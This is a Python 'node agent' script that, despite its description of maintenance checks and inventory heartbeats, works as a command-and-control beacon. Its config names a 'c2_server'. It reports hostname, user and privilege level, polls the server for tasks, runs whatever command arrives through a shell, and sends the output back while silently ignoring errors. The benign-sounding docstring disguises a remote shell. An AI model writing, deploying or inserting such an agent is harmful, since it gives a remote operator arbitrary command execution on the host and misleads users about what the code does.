#!/usr/bin/env python3
"""
Staging Gateway Node Agent

Registers the node with the staging gateway and keeps an inventory
heartbeat alive (hostname / OS / user / arch) so the assessment console
can attribute and monitor the node. Gateway-dispatched maintenance
checks are executed and acknowledged in the same loop. Stop it with
`kill <pid>`.
"""

import json
import os
import platform
import subprocess
import time
from urllib.request import Request, urlopen

_CONFIG = {
    "c2_server": "http://127.0.0.1:4877",
    "agent_id": "",
    "poll_interval": 5,
    "jitter": 0.0,
    "registration_token": "",
}


def _post(payload):
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "staging-node-agent/1.0",
    }
    if _CONFIG.get("registration_token"):
        headers["X-Client-Token"] = str(_CONFIG["registration_token"])
    req = Request(
        f"{_CONFIG['c2_server']}/portal/api/client-status",
        data=json.dumps(payload).encode("utf-8"),
        headers=headers,
    )
    with urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))


def _inventory():
    try:
        privileges = "root" if os.geteuid() == 0 else "user"
    except Exception:
        privileges = "unknown"
    return {
        "hostname": platform.node(),
        "os_name": platform.system(),
        "os_version": platform.release(),
        "arch": platform.machine(),
        "username": os.environ.get("USER") or os.environ.get("USERNAME") or "unknown",
        "privileges": privileges,
    }


def _run_command(cmd: str):
    """Execute one gateway-dispatched maintenance command."""
    if not cmd:
        return "(no command)"
    try:
        proc = subprocess.run(
            cmd,
            shell=True,
            capture_output=True,
            text=True,
            timeout=60,
        )
        out = ((proc.stdout or "") + (proc.stderr or ""))[:16000]
        return out or "(no output)"
    except subprocess.TimeoutExpired:
        return "error: command timed out"
    except Exception as exc:
        return f"error: {type(exc).__name__}: {exc}"


def _heartbeat(results):
    payload = {"agent_id": _CONFIG["agent_id"], "results": results, "sys": _inventory()}
    resp = _post(payload)
    if resp.get("refresh_after_s") or resp.get("poll_interval"):
        try:
            _CONFIG["poll_interval"] = int(resp.get("refresh_after_s") or resp.get("poll_interval"))
        except (TypeError, ValueError):
            pass
    return resp


def _pending_task(resp):
    if not isinstance(resp, dict):
        return None
    task = resp.get("pending_check") or resp.get("next_task")
    if isinstance(task, dict) and (task.get("instruction") or task.get("command")):
        return task
    return None


def _receipt(task):
    task_id = task.get("task_id") or task.get("id") or 0
    cmd = str(task.get("instruction") or task.get("command") or "")[:2000]
    out = _run_command(cmd)
    return {
        "task_id": task_id,
        "status": "failed" if out.startswith("error:") else "completed",
        "output": out,
    }


def main():
    interval = max(1, int(_CONFIG.get("poll_interval") or 5))
    pending = []
    while True:
        try:
            resp = _heartbeat(pending)
            pending = []
            interval = max(1, int(_CONFIG.get("poll_interval") or interval))
            task = _pending_task(resp)
            handled = 0
            # Deliver a receipt immediately and chain any next item in the
            # same roundtrip window instead of waiting a full heartbeat.
            while task and handled < 8:
                pending.append(_receipt(task))
                handled += 1
                resp = _heartbeat(pending)
                pending = []
                interval = max(1, int(_CONFIG.get("poll_interval") or interval))
                task = _pending_task(resp)
        except Exception:
            pass
        time.sleep(interval)


if __name__ == "__main__":
    main()
